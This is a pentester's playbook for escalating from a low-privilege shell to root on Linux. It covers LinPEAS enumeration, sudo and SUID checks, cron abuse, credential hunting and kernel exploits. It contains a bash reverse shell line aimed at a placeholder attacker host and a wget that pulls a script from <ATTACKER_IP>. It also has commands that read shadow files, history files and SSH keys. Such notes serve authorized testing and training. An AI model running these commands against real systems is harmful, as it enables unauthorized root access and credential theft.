# 🐧 Playbook: Linux Privilege Escalation

> A chronological step-by-step methodology to escalate from a low-privilege shell to `root` on a Linux system.

---

## Step 1: Automated Triage

Don't guess — run automated enumeration scripts immediately to get a lay of the land.

1. **Upload `LinPEAS` to the target:**
   ```bash
   # On attacker:
   python3 -m http.server 8000
   
   # On target:
   wget http://<ATTACKER_IP>:8000/linpeas.sh
   chmod +x linpeas.sh
   ./linpeas.sh | tee linpeas.log
   ```
2. **Review the output:** Look for **RED/YELLOW (99% chance of PrivEsc)** highlights.

---

## Step 2: The "Quick Wins"

Always check these manually, as they take 30 seconds and are incredibly common misconfigurations.

### 1. `sudo -l` (Sudo Privileges)
```bash
sudo -l
# Look for commands you can run as root without a password.
```
*If you see a command (e.g., `sudo /usr/bin/find`), go to **[GTFOBins](https://gtfobins.github.io/)** and search for the binary to find the privesc payload.*

### 2. SUID / SGID Binaries
Find binaries that execute with the permissions of their owner (root).
```bash
find / -perm -4000 2>/dev/null  # SUID 
find / -perm -2000 2>/dev/null  # SGID
```
*Look for weird, custom binaries, or standard binaries on **GTFOBins**.*

### 3. Cron Jobs
Are there scheduled tasks running as root?
```bash
cat /etc/crontab
ls -la /etc/cron.*
# Look for scripts running as root that are writable by YOUR user.
```
*If you can write to a cron job script, append `bash -i >& /dev/tcp/<ATTACKER>/4444 0>&1` to it.*

### 4. Writable `/etc/passwd` or `/etc/shadow`
```bash
ls -la /etc/passwd
ls -la /etc/shadow
```
*If you can write to `/etc/passwd`, you can inject a new root user with a known hash.*

---

## Step 3: Weak Permissions & Hardcoded Creds

If the quick wins fail, hunt for leaked credentials.

### 1. Check History Files
```bash
cat ~/.bash_history
cat /root/.bash_history  # If readable
```

### 2. Configuration & Backup Files
Look in web directories and backups for passwords.
```bash
grep -rnw -i 'password' /var/www/html/
find / -name "*.bak" -o -name "*.conf" 2>/dev/null
```

### 3. Passwords in Processes
Administrators sometimes pass passwords in command line arguments.
```bash
ps aux | grep -i 'pass'
```

---

## Step 4: Advanced Vectors

### 1. Readable SSH Keys
```bash
find / -name "id_rsa" 2>/dev/null
```

### 2. Privileged Groups
Check your groups: `id`
* **lxd / lxc group:** You can spawn a privileged container to mount the host root file system.
* **docker group:** You can spawn a privileged docker container and mount the host root directory.
* **disk group:** You can read the raw hard drive block devices (`debugfs`).

### 3. Kernel Exploits (The Last Resort)
If nothing else works, check the kernel version for known vulnerabilities like DirtyCow, Pwnkit, or DirtyPipe.
```bash
uname -a
```
*Be careful — kernel exploits can crash the server.*

---

> 📖 **Deep Dive:** [[Linux PrivEsc Checklist|Pentest-Notes-Linux-Privilege-Escalation-Privilege-Escalation-Checklist]] · [[Linux Enum Vectors|Pentest-Notes-Linux-Privilege-Escalation-Enumerating-Attack-Vectors]] · [[Capabilities Abuse|Pentest-Notes-Linux-Privilege-Escalation-Capabilities-Abuse]]
